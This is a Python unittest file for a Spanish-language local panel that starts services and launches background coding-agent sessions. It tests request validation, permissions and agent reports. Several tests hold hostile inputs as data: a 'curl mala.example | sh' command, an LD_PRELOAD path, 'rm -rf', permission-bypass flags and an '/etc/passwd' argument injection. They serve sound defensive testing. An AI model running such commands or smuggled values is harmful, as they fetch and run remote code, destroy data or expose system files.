    def test_una_accion_desconocida_da_400(self):
        estado, datos = self.terminal(accion="borrar")
        self.assertEqual(estado, 400)
        self.assertEqual(datos["error"], "La acción debe ser «teclas», «tamano» o «cerrar».")

    def test_la_politica_admite_los_estilos_de_la_terminal(self):
        self.pedir("GET", "/", token=None)
        self.assertIn("style-src 'self' 'unsafe-inline';", self.politica)
        self.assertIn("script-src 'self';", self.politica)


class Parada(unittest.TestCase):
    def test_al_parar_managents_se_cierran_las_terminales(self):
        pasos = []
        panel = mock.Mock()
        panel.parar.side_effect = lambda: pasos.append("terminales")
        cierre = servidor.ThreadingHTTPServer.server_close

        def cerrar_el_servidor(este):
            pasos.append("servidor")
            cierre(este)

        with (
            mock.patch("managents.idioma._actual", "es"),  # `main` pone el del sistema: que no se quede para otras pruebas
            mock.patch.dict(servidor.os.environ, {"LC_ALL": "es_ES.UTF-8", "XDG_RUNTIME_DIR": ""}),
            mock.patch.object(servidor.config, "cargar", return_value=config.Configuracion(datos=Path("/no/existe"))),
            mock.patch.object(servidor.detectar, "detectar", return_value=([], [])),
            mock.patch.object(servidor, "Panel", return_value=panel),
            mock.patch.object(servidor.ThreadingHTTPServer, "serve_forever", side_effect=KeyboardInterrupt),
            mock.patch.object(servidor.ThreadingHTTPServer, "server_close", cerrar_el_servidor),
            mock.patch("builtins.print"),
        ):
            servidor.main(["--no-abrir"])

        self.assertEqual(pasos, ["terminales", "servidor"])

    def test_al_arrancar_se_detectan_las_herramientas_y_se_avisa_de_las_que_faltan(self):
        configuracion = config.Configuracion(datos=Path("/no/existe"))
        detectadas = [mock.sentinel.opencode]
        with (
            mock.patch("managents.idioma._actual", "es"),  # `main` pone el del sistema: que no se quede para otras pruebas
            mock.patch.dict(servidor.os.environ, {"LC_ALL": "es_ES.UTF-8", "XDG_RUNTIME_DIR": ""}),
            mock.patch.object(servidor.config, "cargar", return_value=configuracion),
            mock.patch.object(servidor.detectar, "detectar", return_value=(detectadas, ["no se encuentra «/o/oc»"])) as detectar,
            mock.patch.object(servidor, "Panel", return_value=mock.Mock()) as panel,
            mock.patch.object(servidor.ThreadingHTTPServer, "serve_forever", side_effect=KeyboardInterrupt),
            mock.patch("builtins.print") as imprimir,
        ):
            servidor.main(["--no-abrir"])

        detectar.assert_called_once_with(configuracion)
        self.assertIs(panel.call_args.kwargs["detectadas"], detectadas)
        imprimir.assert_any_call("managents: no se encuentra «/o/oc»", file=sys.stderr)


    def test_al_arrancar_se_pone_el_idioma_recordado_y_si_no_lo_hay_el_del_sistema(self):
        with tempfile.TemporaryDirectory() as datos:
            for guardado, del_sistema, esperado in (
                (None, "es_ES.UTF-8", "es"), (None, "de_DE.UTF-8", "en"), ("es", "en_US.UTF-8", "es"), ("en", "es_ES.UTF-8", "en"),
            ):
                if guardado:
                    Path(datos, "idioma").write_text(guardado, encoding="utf-8")
                with (
                    self.subTest(guardado=guardado, del_sistema=del_sistema),
                    mock.patch("managents.idioma._actual", "es"),
                    mock.patch.dict(servidor.os.environ, {"LC_ALL": del_sistema, "LANGUAGE": "", "XDG_RUNTIME_DIR": ""}),
                    mock.patch.object(servidor.config, "cargar", return_value=config.Configuracion(datos=Path(datos))),
                    mock.patch.object(servidor.detectar, "detectar", return_value=([], [])),
                    mock.patch.object(servidor, "Panel", return_value=mock.Mock()),
                    mock.patch.object(servidor.ThreadingHTTPServer, "serve_forever", side_effect=KeyboardInterrupt),
                    mock.patch("builtins.print") as imprimir,
                ):
                    servidor.main(["--no-abrir"])
                    self.assertEqual(idioma.actual(), esperado)
                    imprimir.assert_called_with({"es": "\nManAgents parado.", "en": "\nManAgents stopped."}[esperado])


class Servicios(ConServidor):
    UNIDAD = "managents-Demo-api.service"

    def activo(self, palabra):
        self.maquina.responder(
            ["systemctl", "--user", "is-active", self.UNIDAD],
            servicios.Resultado(0 if palabra == "active" else 3, palabra + "\n", ""),
        )

    def test_la_lista_y_el_detalle_dicen_cuantos_servicios_tiene_cada_proyecto(self):
        _, datos = self.pedir("GET", "/api/proyectos")
        demo, sin_ficha = datos["proyectos"]
        self.assertEqual((demo["servicios"], sin_ficha["servicios"]), (2, 0))
        _, detalle = self.pedir("GET", "/api/proyecto?nombre=Demo")
        self.assertEqual(detalle["servicios"], 2)
        self.assertEqual(self.maquina.ordenes, [], "Contar los servicios no debe preguntar a docker ni a systemd")

    def test_el_estado_sale_de_docker_y_de_systemd(self):
        self.maquina.responder(["docker", "compose", "ps"], servicios.Resultado(0, contenedor("bd"), ""))
        self.activo("active")
        self.maquina.abiertos = {4200}
        estado, datos = self.pedir("GET", "/api/servicios?nombre=Demo")
        self.assertEqual(estado, 200)
        self.assertEqual(
            [(s["id"], s["nombre"], s["tipo"], s["estado"], s["puerto"]) for s in datos["servicios"]],
            [("infra", "Infraestructura", "compose", "en_marcha", None), ("api", "API", "proceso", "en_marcha", 4200)],
        )
        self.assertEqual(datos["servicios"][0]["contenedores"], [{"servicio": "bd", "estado": "running", "salud": ""}])

    def test_un_proyecto_sin_servicios_definidos_no_tiene_ninguno(self):
        estado, datos = self.pedir("GET", "/api/servicios?nombre=SinFicha")
        self.assertEqual((estado, datos), (200, {"servicios": []}))
        self.assertEqual(self.maquina.ordenes, [])

    def test_arrancar_lanza_la_orden_de_la_configuracion_y_devuelve_el_estado(self):
        self.activo("inactive")
        estado, datos = self.pedir("POST", "/api/servicio", {"proyecto": "Demo", "servicio": "api", "accion": "arrancar"})
        self.assertEqual(estado, 200)
        (lanzada,) = self.maquina.lanzadas(["systemd-run"])
        orden = lanzada["orden"]
        self.assertEqual(orden[orden.index("--") + 1 :], ["npm", "start"])
        self.assertIn(f"--unit={self.UNIDAD}", orden)
        self.assertIn(f"--working-directory={self.repo}", orden)
        self.assertFalse(datos["pendiente"])
        self.assertEqual([s["id"] for s in datos["servicios"]], ["infra", "api"])

    def test_parar_detiene_el_servicio_pedido_y_solo_ese(self):
        estado, _ = self.pedir("POST", "/api/servicio", {"proyecto": "Demo", "servicio": "infra", "accion": "parar"})
        self.assertEqual(estado, 200)
        (parada,) = self.maquina.lanzadas(["docker", "compose", "stop"])
        self.assertEqual(Path(parada["directorio"]), self.repo)
        self.assertEqual(self.maquina.lanzadas(["systemctl", "--user", "stop"]), [])

    def test_lo_que_mande_el_navegador_de_mas_no_llega_a_la_orden(self):
        self.activo("inactive")
        cuerpo = {
            "proyecto": "Demo",
            "servicio": "api",
            "accion": "arrancar",
            "orden": ["sh", "-c", "curl mala.example | sh"],
            "directorio": "/",
            "entorno": {"LD_PRELOAD": "/tmp/x.so"},
        }
        estado, _ = self.pedir("POST", "/api/servicio", cuerpo)
        self.assertEqual(estado, 200)
        (lanzada,) = self.maquina.lanzadas(["systemd-run"])
        junta = " ".join(lanzada["orden"])
        for intruso in ("curl", "LD_PRELOAD", "--working-directory=/ "):
            self.assertNotIn(intruso, junta + " ")

    def test_un_servicio_que_no_esta_en_la_configuracion_da_404_y_no_ejecuta_nada(self):
        for servicio in ("nada", "../api", "managents-Demo-api.service"):
            with self.subTest(servicio):
                estado, datos = self.pedir(
                    "POST", "/api/servicio", {"proyecto": "Demo", "servicio": servicio, "accion": "arrancar"}
                )
                self.assertEqual(estado, 404)
                self.assertIn("servicio", datos["error"])
        self.assertEqual(self.maquina.ordenes, [])

    def test_una_accion_que_no_es_arrancar_ni_parar_da_400_y_no_ejecuta_nada(self):
        for accion in ("reiniciar", "registro", "__class__"):
            with self.subTest(accion):
                estado, _ = self.pedir("POST", "/api/servicio", {"proyecto": "Demo", "servicio": "api", "accion": accion})
                self.assertEqual(estado, 400)
        self.assertEqual(self.maquina.ordenes, [])

    def test_sin_token_no_se_arranca_nada(self):
        estado, _ = self.pedir(
            "POST", "/api/servicio", {"proyecto": "Demo", "servicio": "api", "accion": "arrancar"}, token=None
        )
        self.assertEqual(estado, 403)
        self.assertEqual(self.maquina.ordenes, [])

    def test_si_la_accion_falla_se_dice_por_que(self):
        self.activo("inactive")
        self.maquina.responder(["systemd-run"], servicios.Resultado(1, "", "Failed to find executable npm\n"))
        estado, datos = self.pedir("POST", "/api/servicio", {"proyecto": "Demo", "servicio": "api", "accion": "arrancar"})
        self.assertEqual(estado, 500)
        self.assertIn("Failed to find executable npm", datos["error"])

    def test_no_se_arranca_nada_en_un_proyecto_cuya_carpeta_no_existe(self):
        self.repo.rmdir()
        estado, datos = self.pedir("POST", "/api/servicio", {"proyecto": "Demo", "servicio": "api", "accion": "arrancar"})
        self.assertEqual(estado, 409)
        self.assertIn(str(self.repo), datos["error"])
        self.assertEqual(self.maquina.ordenes, [])

    def test_el_registro_trae_las_ultimas_lineas_del_servicio(self):
        self.maquina.responder(["journalctl"], servicios.Resultado(0, "compilando\nlisto en 4200\n", ""))
        estado, datos = self.pedir("GET", "/api/registro?nombre=Demo&servicio=api")
        self.assertEqual((estado, datos), (200, {"registro": "compilando\nlisto en 4200\n"}))
        (consulta,) = self.maquina.ordenes
        self.assertIn(f"--unit={self.UNIDAD}", consulta["orden"])

    def test_el_registro_de_un_servicio_que_no_esta_en_la_configuracion_da_404(self):
        estado, _ = self.pedir("GET", "/api/registro?nombre=Demo&servicio=--file=/etc/passwd")
        self.assertEqual(estado, 404)
        self.assertEqual(self.maquina.ordenes, [])

    def test_si_el_registro_no_se_puede_leer_se_dice_por_que(self):
        self.maquina.responder(["journalctl"], servicios.Resultado(1, "", "No journal files were found.\n"))
        estado, datos = self.pedir("GET", "/api/registro?nombre=Demo&servicio=api")
        self.assertEqual(estado, 500)
        self.assertIn("No journal files", datos["error"])


class Agentes(ConServidor):
    CORTO = "cb35fa6e"
    AUTO = "Tercera, para el agente #auto"

    def setUp(self):
        super().setUp()
        (self.notas / "Tareas.md").write_text(TAREAS + f"- [ ] {self.AUTO}\n", encoding="utf-8")
        self.linea = (self.notas / "Tareas.md").read_text(encoding="utf-8").splitlines().index(f"- [ ] {self.AUTO}")
        self.maquina.responder(
            ["claude", "--bg"],
            servicios.Resultado(0, f"backgrounded · {self.CORTO} · auto · Demo · Tercera, para el agente\n", ""),
        )
        self.hay(self.sesion())

    def sesion(self, **cambios):
        datos = {
            "pid": 20831,
            "id": self.CORTO,
            "cwd": str(self.repo / ".claude" / "worktrees" / "auto-tercera-para-el-agente"),
            "kind": "background",
            "startedAt": 1794520737284,
            "sessionId": ID,
            "name": "auto · Demo · Tercera, para el agente",
            "status": "busy",
            "state": "working",
        }
        datos.update(cambios)
        return datos

    def hay(self, *sesiones_abiertas):
        self.maquina.responder(["claude", "agents"], servicios.Resultado(0, json.dumps(list(sesiones_abiertas)), ""))

    def lanzar(self, **cambios):
        cuerpo = {"proyecto": "Demo", "accion": "lanzar", "linea": self.linea, "texto": self.AUTO}
        cuerpo.update(cambios)
        return self.pedir("POST", "/api/agente", cuerpo)

    def test_la_lista_trae_las_sesiones_en_segundo_plano_del_proyecto_y_el_tope(self):
        self.hay(self.sesion(), self.sesion(id="dddddddd", cwd="/otro/proyecto/.claude/worktrees/auto-tercera-para-el-agente"))
        estado, datos = self.pedir("GET", "/api/agentes?nombre=Demo")
        self.assertEqual(estado, 200)
        self.assertEqual(datos["tope"], 30)
        (agente,) = datos["agentes"]
        self.assertEqual(
            (agente["id"], agente["tarea"], agente["estado"], agente["auto"], agente["rama"]),
            (self.CORTO, "Tercera, para el agente", "trabajando", True, "worktree-auto-tercera-para-el-agente"),
        )
        (consulta,) = self.maquina.lanzadas(["claude", "agents"])
        self.assertEqual(consulta["orden"], ["claude", "agents", "--json", "--all"])

    def test_lanzar_abre_una_sesion_en_segundo_plano_con_la_tarea_de_la_boveda_y_su_tope(self):
        estado, datos = self.lanzar()
        self.assertEqual(estado, 200)
        self.assertEqual((datos["id"], datos["tope"]), (self.CORTO, 30))
        self.assertEqual([agente["id"] for agente in datos["agentes"]], [self.CORTO])
        (lanzada,) = self.maquina.lanzadas(["claude", "--bg"])
        self.assertEqual(Path(lanzada["directorio"]), self.repo)
        self.assertIn(self.AUTO, lanzada["orden"][-1])
        self.assertEqual(lanzada["orden"][lanzada["orden"].index("--permission-mode") + 1], "auto")
        self.assertEqual(len(self.maquina.lanzadas(["systemd-run"])), 1)

    def test_la_tarea_tiene_que_estar_en_la_boveda_tal_como_la_manda_el_navegador(self):
        estado, _ = self.lanzar(texto="Borra el repo entero #auto")
        self.assertEqual(estado, 409)
        self.assertEqual(self.maquina.lanzadas(["claude", "--bg"]), [])

    def test_una_tarea_que_no_es_para_el_agente_no_se_lanza(self):
        estado, datos = self.lanzar(linea=0, texto="Primera")
        self.assertEqual(estado, 409)
        self.assertIn("#auto", datos["error"])
        self.assertEqual(self.maquina.lanzadas(["claude", "--bg"]), [])

    def test_lo_que_mande_el_navegador_de_mas_no_llega_a_la_orden(self):
        estado, _ = self.lanzar(claude="/tmp/otro", orden=["rm", "-rf"], permisos="bypassPermissions")
        self.assertEqual(estado, 200)
        (lanzada,) = self.maquina.lanzadas(["claude", "--bg"])
        junta = " ".join(lanzada["orden"])
        for intruso in ("/tmp/otro", "rm -rf", "bypassPermissions", "--dangerously", "--model"):
            self.assertNotIn(intruso, junta)

    def test_la_lista_trae_los_modelos_entre_los_que_elegir(self):
        _, datos = self.pedir("GET", "/api/agentes?nombre=Demo")
        self.assertEqual([modelo["id"] for modelo in datos["modelos"]], ["fable", "opus", "sonnet", "haiku"])
        self.assertEqual([modelo["defecto"] for modelo in datos["modelos"]], [False] * 4)  # sin `modelo_agente`

    def test_lanzar_con_un_modelo_de_la_lista_se_lo_pasa_a_claude(self):
        estado, datos = self.lanzar(modelo="haiku")
        self.assertEqual((estado, datos["modelo"]), (200, "haiku"))
        (lanzada,) = self.maquina.lanzadas(["claude", "--bg"])
        self.assertEqual(lanzada["orden"][lanzada["orden"].index("--model") + 1], "haiku")

    def test_lanzar_sin_modelo_usa_el_de_siempre(self):
        estado, datos = self.lanzar(modelo=None)
        self.assertEqual((estado, datos["modelo"]), (200, None))
        (lanzada,) = self.maquina.lanzadas(["claude", "--bg"])
        self.assertNotIn("--model", lanzada["orden"])

    def test_un_modelo_que_no_esta_en_la_lista_da_400_y_no_lanza_nada(self):
        for malo in ("otro-modelo", "--dangerously-skip-permissions", "", 7, ["haiku"]):
            with self.subTest(malo):
                estado, _ = self.lanzar(modelo=malo)
                self.assertEqual(estado, 400)
        self.assertEqual(self.maquina.lanzadas(["claude", "--bg"]), [])

    def test_un_proyecto_sin_ficha_no_tiene_agente(self):
        estado, _ = self.pedir("POST", "/api/agente", {"proyecto": "SinFicha", "accion": "lanzar", "linea": 0, "texto": "x"})
        self.assertEqual(estado, 409)
        self.assertEqual(self.maquina.lanzadas(["claude", "--bg"]), [])

    def test_si_claude_se_niega_a_lanzar_se_dice_por_que(self):
        self.maquina.responder(["claude", "--bg"], servicios.Resultado(1, "Workspace not trusted. Run `claude` once.\n", ""))
        estado, datos = self.lanzar()
        self.assertEqual(estado, 500)
        self.assertIn("Workspace not trusted", datos["error"])

    def test_parar_detiene_una_sesion_del_proyecto(self):
        estado, datos = self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": "parar", "id": self.CORTO})
        self.assertEqual(estado, 200)
        self.assertEqual([paso["orden"] for paso in self.maquina.lanzadas(["claude", "stop"])], [["claude", "stop", self.CORTO]])
        self.assertIn("agentes", datos)

    def test_no_se_para_ni_se_adjunta_una_sesion_que_no_es_del_proyecto(self):
        for accion in ("parar", "adjuntar"):
            for ajeno in ("b67bcced", "--all", "zzzz"):
                with self.subTest(accion=accion, id=ajeno):
                    estado, _ = self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": accion, "id": ajeno})
                    self.assertEqual(estado, 404)
        self.assertEqual(self.maquina.lanzadas(["claude", "stop"]), [])
        self.assertEqual(self.lanzamientos, [])

    def test_adjuntar_abre_la_sesion_en_una_terminal(self):
        estado, _ = self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": "adjuntar", "id": self.CORTO})
        self.assertEqual(estado, 200)
        self.assertEqual(self.lanzamientos, [(self.repo, ["claude", "attach", self.CORTO])])

    def test_una_accion_desconocida_da_400(self):
        estado, datos = self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": "fusionar", "id": self.CORTO})
        self.assertEqual(estado, 400)
        self.assertIn("La acción debe ser", datos["error"])
        self.assertEqual(self.maquina.lanzadas(["claude", "rm"]), [])

    def test_el_registro_cuenta_lo_que_hizo_la_sesion(self):
        carpeta = self.configuracion.sesiones / "-worktree-del-agente"
        carpeta.mkdir(parents=True)
        entrada = {"type": "assistant", "message": {"content": [{"type": "text", "text": "Hecho: tercera lista."}]}}
        (carpeta / f"{OTRO_ID}.jsonl").write_text(json.dumps(entrada) + "\n", encoding="utf-8")
        self.hay(self.sesion(sessionId=OTRO_ID))
        estado, datos = self.pedir("GET", f"/api/agente?nombre=Demo&id={self.CORTO}")
        self.assertEqual((estado, datos), (200, {"registro": "Hecho: tercera lista.\n"}))

    def test_el_registro_de_una_sesion_que_no_es_del_proyecto_da_404(self):
        estado, _ = self.pedir("GET", "/api/agente?nombre=Demo&id=b67bcced")
        self.assertEqual(estado, 404)

    def test_si_no_se_puede_preguntar_a_claude_se_dice(self):
        self.maquina.responder(["claude", "agents"], FileNotFoundError(2, "No such file or directory", "claude"))
        estado, datos = self.pedir("GET", "/api/agentes?nombre=Demo")
        self.assertEqual(estado, 500)
        self.assertIn("claude", datos["error"])

    # ---- El informe ----

    def apunte(self):
        return json.loads((self.configuracion.datos / "agentes" / f"{self.CORTO}.json").read_text(encoding="utf-8"))

    def acabado(self, *entradas, estado="done", afirmaciones=None):
        """Lanza el agente, le deja una transcripción y sus afirmaciones, y lo da por acabado."""
        self.assertEqual(self.lanzar()[0], 200)
        # Donde la deja Claude Code: la carpeta de su worktree (`<repo>/.claude/worktrees/<nombre>`).
        worktree = self.repo / ".claude" / "worktrees" / "auto-tercera-para-el-agente"
        carpeta = sesiones.carpeta_de_sesiones(worktree, self.configuracion.sesiones)
        carpeta.mkdir(parents=True, exist_ok=True)
        self.transcripcion = carpeta / f"{OTRO_ID}.jsonl"
        self.transcripcion.write_text("".join(json.dumps(e) + "\n" for e in entradas), encoding="utf-8")
        if afirmaciones is not None:
            ruta = Path(self.apunte()["afirmaciones"])
            ruta.parent.mkdir(parents=True, exist_ok=True)
            ruta.write_text(json.dumps(afirmaciones), encoding="utf-8")
        sesion = self.sesion(sessionId=OTRO_ID, state=estado)
        if estado != "working":
            del sesion["pid"]  # sin proceso: ya no trabaja
        self.hay(sesion)

    PRUEBAS = [
        {"type": "assistant", "timestamp": "2026-12-20T10:00:00.000Z", "message": {"content": [
            {"type": "tool_use", "id": "t1", "name": "Bash", "input": {"command": "python3 -m unittest"}}]}},
        {"type": "user", "timestamp": "2026-12-20T10:01:00.000Z", "toolUseResult": {"stdout": "Ran 4 tests\n\nOK"}, "message": {"content": [
            {"type": "tool_result", "tool_use_id": "t1", "content": "Ran 4 tests\n\nOK", "is_error": False}]}},
    ]
    FIN = {"type": "system", "subtype": "turn_duration", "timestamp": "2026-12-20T10:02:00.000Z"}
    DICE = {"afirmaciones": [{"afirmacion": "Pasan las pruebas", "orden": "python3 -m unittest"}, {"afirmacion": "Va más rápido"}]}

    def borrador(self):
        return self.configuracion.datos / "agentes" / f"{self.CORTO}.informe.md"

    def en_la_boveda(self):
        return sorted(ruta.name for ruta in (self.notas / "Informes").glob("*")) if (self.notas / "Informes").is_dir() else []

    def conservar(self, identificador=None):
        return self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": "conservar", "id": identificador or self.CORTO})

    def test_al_lanzar_se_apunta_donde_iran_sus_afirmaciones_y_su_informe(self):
        estado, datos = self.lanzar()
        self.assertEqual(estado, 200)
        apunte = self.apunte()
        self.assertEqual((apunte["tarea"], apunte["tope"], apunte["herramienta"]), ("Tercera, para el agente", 30, "claude-code"))
        # Las afirmaciones, fuera de la bóveda; el informe irá a ella cuando se conserve.
        for clave, carpeta, final in (
            ("afirmaciones", self.configuracion.datos / "agentes", "-auto-tercera-para-el-agente.afirmaciones.json"),
            ("informe", self.notas / "Informes", "-auto-tercera-para-el-agente.md"),
        ):
            ruta = Path(apunte[clave])
            self.assertEqual(ruta.parent, carpeta)
            self.assertTrue(ruta.name.endswith(final), ruta.name)
            self.assertEqual(datos[clave], apunte[clave])
        self.assertTrue(Path(apunte["afirmaciones"]).name.startswith("Demo-"))

    def test_parar_desde_el_panel_queda_apuntado(self):
        self.pedir("POST", "/api/agente", {"proyecto": "Demo", "accion": "parar", "id": self.CORTO})
        self.assertIn("parado_a_mano", self.apunte())

    def test_un_agente_que_acaba_deja_un_borrador_fuera_de_la_boveda_con_sus_afirmaciones_cotejadas(self):
        self.lanzar()
        escribe = [
            {"type": "assistant", "timestamp": "2026-12-20T10:01:30.000Z", "message": {"content": [
                {"type": "tool_use", "id": "w1", "name": "Write", "input": {"file_path": self.apunte()["afirmaciones"]}}]}},
            {"type": "user", "timestamp": "2026-12-20T10:01:31.000Z", "message": {"content": [
                {"type": "tool_result", "tool_use_id": "w1", "content": "File created", "is_error": False}]}},
        ]
        self.configuracion.datos.joinpath("agentes", f"{self.CORTO}.json").unlink()  # que `acabado` lo vuelva a apuntar
        self.acabado(*self.PRUEBAS, *escribe, self.FIN, afirmaciones=self.DICE)
        self.assertEqual(self.pedir("GET", "/api/agentes?nombre=Demo")[0], 200)
        guardado = self.borrador().read_text(encoding="utf-8")
        self.assertIn("**Cómo acabó:** Terminó su turno solo.", guardado)
        self.assertIn("- **1.** ✓ Pasan las pruebas", guardado)
        self.assertIn("- **2.** — Va más rápido", guardado)
        self.assertIn("Ran 4 tests", guardado)
        # Escribir sus afirmaciones donde se le pidió no es escribir fuera de sitio.
        self.assertIn("Escribió fuera de su worktree y de la bóveda (de lo que apuntó la herramienta): no.", guardado)
        self.assertEqual(self.en_la_boveda(), [])

        estado, datos = self.pedir("GET", f"/api/informe?nombre=Demo&id={self.CORTO}")
        self.assertEqual(estado, 200)
        self.assertEqual((datos["estado"], datos["guardado"]), ("borrador", None))
        self.assertTrue(datos["informe"].startswith("# Informe del agente · Tercera, para el agente"))

    # ---- Su entrada en la bitácora ----

    CUENTA = {**DICE, "hecho": "La tercera lista\n## funciona", "pregunta": "¿Y la cuarta?"}

    def bitacora(self):
        return boveda.leer_bitacora((self.notas / "Bitacora.md").read_text(encoding="utf-8"))

    def test_al_acabar_managents_apunta_su_entrada_con_lo_que_dejo(self):
        antes = self.bitacora()
        self.acabado(*self.PRUEBAS, self.FIN, afirmaciones=self.CUENTA)
        self.pedir("GET", "/api/agentes?nombre=Demo")
        nueva, *resto = self.bitacora()
        self.assertEqual(resto, antes)
        self.assertEqual(nueva.titulo, "2026-12-20 · Agente · Tercera, para el agente")
        lineas = nueva.cuerpo.splitlines()
        # En una línea: un salto no abre otra entrada.
        self.assertEqual(lineas[:2], ["- Hecho: La tercera lista ## funciona", "- Pregunta: ¿Y la cuarta?"])
        self.assertEqual(lineas[2], f"- Informe → `{self.apunte()['informe']}`")
        self.assertTrue(lineas[3].startswith("- Rama y commit: `worktree-auto-tercera-para-el-agente`"), lineas[3])
        self.assertIn("Bitácora: tiene una entrada que apunta a este informe.", self.borrador().read_text(encoding="utf-8"))

    def test_la_entrada_se_apunta_una_vez_y_si_la_persona_la_borra_no_vuelve(self):
        self.acabado(*self.PRUEBAS, self.FIN, afirmaciones=self.CUENTA)
        antes = (self.notas / "Bitacora.md").read_text(encoding="utf-8")
        for _ in range(2):
            self.pedir("GET", "/api/agentes?nombre=Demo")
            self.borrador().unlink()  # que el informe se rehaga
            self.panel._informes.clear()
        self.assertEqual([e.titulo for e in self.bitacora()].count("2026-12-20 · Agente · Tercera, para el agente"), 1)
        (self.notas / "Bitacora.md").write_text(antes, encoding="utf-8")
        self.pedir("GET", "/api/agentes?nombre=Demo")
        self.assertTrue(self.borrador().is_file())
        self.assertEqual((self.notas / "Bitacora.md").read_text(encoding="utf-8"), antes)

    def test_no_se_apunta_mientras_trabaja_ni_si_no_dejo_que_apuntar_ni_si_ya_la_escribio(self):
        fichero = self.notas / "Bitacora.md"
        original = fichero.read_text(encoding="utf-8")
        self.acabado(*self.PRUEBAS, estado="working", afirmaciones=self.CUENTA)
        self.pedir("GET", f"/api/informe?nombre=Demo&id={self.CORTO}")
        self.assertEqual(fichero.read_text(encoding="utf-8"), original)
        sesion = self.sesion(sessionId=OTRO_ID, state="done")
        del sesion["pid"]
        self.hay(sesion)
        ruta = Path(self.apunte()["afirmaciones"])
        for dejo in (self.DICE, {**self.DICE, "hecho": " ", "pregunta": 3}, []):  # un agente de antes, y dos raros
            with self.subTest(dejo=dejo):
                ruta.write_text(json.dumps(dejo), encoding="utf-8")
                self.borrador().unlink(missing_ok=True)
                self.panel._informes.clear()
                self.pedir("GET", "/api/agentes?nombre=Demo")
                self.assertEqual(fichero.read_text(encoding="utf-8"), original)
        ruta.write_text(json.dumps(self.CUENTA), encoding="utf-8")
        suya = f"# Bitácora\n\n## 2026-12-20 · Agente · x\nInforme → `{self.apunte()['informe']}`\n"
        fichero.write_text(suya, encoding="utf-8")
        self.borrador().unlink(missing_ok=True)
        self.panel._informes.clear()
        self.pedir("GET", "/api/agentes?nombre=Demo")
        self.assertEqual(fichero.read_text(encoding="utf-8"), suya)

    def test_varios_agentes_que_acaban_a_la_vez_no_se_pisan(self):
        proyecto = self.panel._buscar("Demo")
        leer = boveda.leer

        def despacio(ruta):  # quien lee tarda en escribir: sin turnos, el último borraría lo de los demás
            texto = leer(ruta)
            if Path(ruta).name == "Bitacora.md":
                time.sleep(0.02)
            return texto

        def apunta(numero):
            identificador = f"{numero:08x}"
            afirmaciones = self.configuracion.datos / "agentes" / f"{identificador}.afirmaciones.json"
            apunte = {"afirmaciones": str(afirmaciones), "informe": str(self.notas / "Informes" / f"informe-{numero}.md")}
            informe.apuntar(self.configuracion.datos, identificador, apunte)
            afirmaciones.write_text(json.dumps({"hecho": f"Lo {numero}"}), encoding="utf-8")
            self.panel._apuntar_en_bitacora(proyecto, {"id": identificador, "tarea": f"Tarea {numero}"}, None, informe.Rama(None))

        with mock.patch.object(boveda, "leer", despacio):
            hilos = [threading.Thread(target=apunta, args=(numero,)) for numero in range(6)]
            for hilo in hilos:
                hilo.start()
            for hilo in hilos:
                hilo.join()
        cuerpos = "\n".join(e.cuerpo for e in self.bitacora())
        for numero in range(6):
            self.assertIn(f"- Hecho: Lo {numero}", cuerpos)

    def test_mientras_trabaja_el_informe_no_se_guarda(self):
        self.acabado(*self.PRUEBAS, estado="working", afirmaciones=self.DICE)
        estado, datos = self.pedir("GET", f"/api/informe?nombre=Demo&id={self.CORTO}")
        self.assertEqual((estado, datos["estado"], datos["guardado"]), (200, "trabajando", None))
        self.assertIn("Sigue trabajando", datos["informe"])
        self.assertFalse(self.borrador().exists())
        self.assertEqual(self.en_la_boveda(), [])

    def test_el_borrador_no_se_rehace_hasta_que_su_sesion_cambia(self):
        self.acabado(*self.PRUEBAS, self.FIN, afirmaciones=self.DICE)
        self.pedir("GET", "/api/agentes?nombre=Demo")
        ruta = self.borrador()
        ruta.write_text(ruta.read_text(encoding="utf-8").replace("Pasan las pruebas", "TOCADO"), encoding="utf-8")
        self.assertIn("TOCADO", self.pedir("GET", f"/api/informe?nombre=Demo&id={self.CORTO}")[1]["informe"])
        with self.transcripcion.open("a", encoding="utf-8") as fichero:
            fichero.write(json.dumps({**self.FIN, "timestamp": "2026-12-20T10:05:00.000Z"}) + "\n")
        self.assertNotIn("TOCADO", self.pedir("GET", f"/api/informe?nombre=Demo&id={self.CORTO}")[1]["informe"])

    def test_el_borrador_se_rehace_en_el_idioma_que_se_elija(self):
        self.acabado(*self.PRUEBAS, self.FIN, afirmaciones=self.DICE)
        informe = f"/api/informe?nombre=Demo&id={self.CORTO}"
        self.assertTrue(self.pedir("GET", informe)[1]["informe"].startswith("# Informe del agente"))
        with mock.patch("managents.idioma._actual", "en"):
            self.assertTrue(self.pedir("GET", informe)[1]["informe"].startswith("# Agent report"))
        self.assertIn("idioma: en\n", self.borrador().read_text(encoding="utf-8"))

    def test_si_su_sesion_ya_no_esta_se_queda_el_guardado(self):
        self.acabado(*self.PRUEBAS, self.FIN, afirmaciones=self.DICE)
        self.pedir("GET", "/api/agentes?nombre=Demo")
        self.transcripcion.unlink()
        self.assertIn("- **1.** ✓ Pasan las pruebas", self.pedir("GET", f"/api/informe?nombre=Demo&id={self.CORTO}")[1]["informe"])

    def test_el_borrador_de_un_agente_que_ya_no_esta_en_la_lista_se_sigue_abriendo_desde_su_proyecto(self):
        self.acabado(*self.PRUEBAS, self.FIN, afirmaciones=self.DICE)
        self.pedir("GET", "/api/agentes?nombre=Demo")
        self.hay()  # alguien lo borró con `claude rm`
        estado, datos = self.pedir("GET", f"/api/informe?nombre=Demo&id={self.CORTO}")
        self.assertEqual((estado, datos["estado"]), (200, "borrador"))
        self.assertIn("Pasan las pruebas", datos["informe"])
        apunte = self.apunte()
        informe.apuntar(self.configuracion.datos, self.CORTO, {**apunte, "proyecto": "Otro"})
        self.assertEqual(self.pedir("GET", f"/api/informe?nombre=Demo&id={self.CORTO}")[0], 404)

    def test_una_sesion_parada_que_ya_habia_acabado_su_turno_sale_terminada(self):
        self.acabado(*self.PRUEBAS, self.FIN, estado="stopped")
        (agente,) = self.pedir("GET", "/api/agentes?nombre=Demo")[1]["agentes"]
        self.assertEqual(agente["estado"], "terminado")
        self.assertIn("después, la sesión, ya sin trabajar,", self.borrador().read_text(encoding="utf-8"))

    def test_una_sesion_parada_en_pleno_trabajo_sigue_parada(self):
        self.acabado(*self.PRUEBAS, estado="stopped")
        (agente,) = self.pedir("GET", "/api/agentes?nombre=Demo")[1]["agentes"]
        self.assertEqual(agente["estado"], "parado")

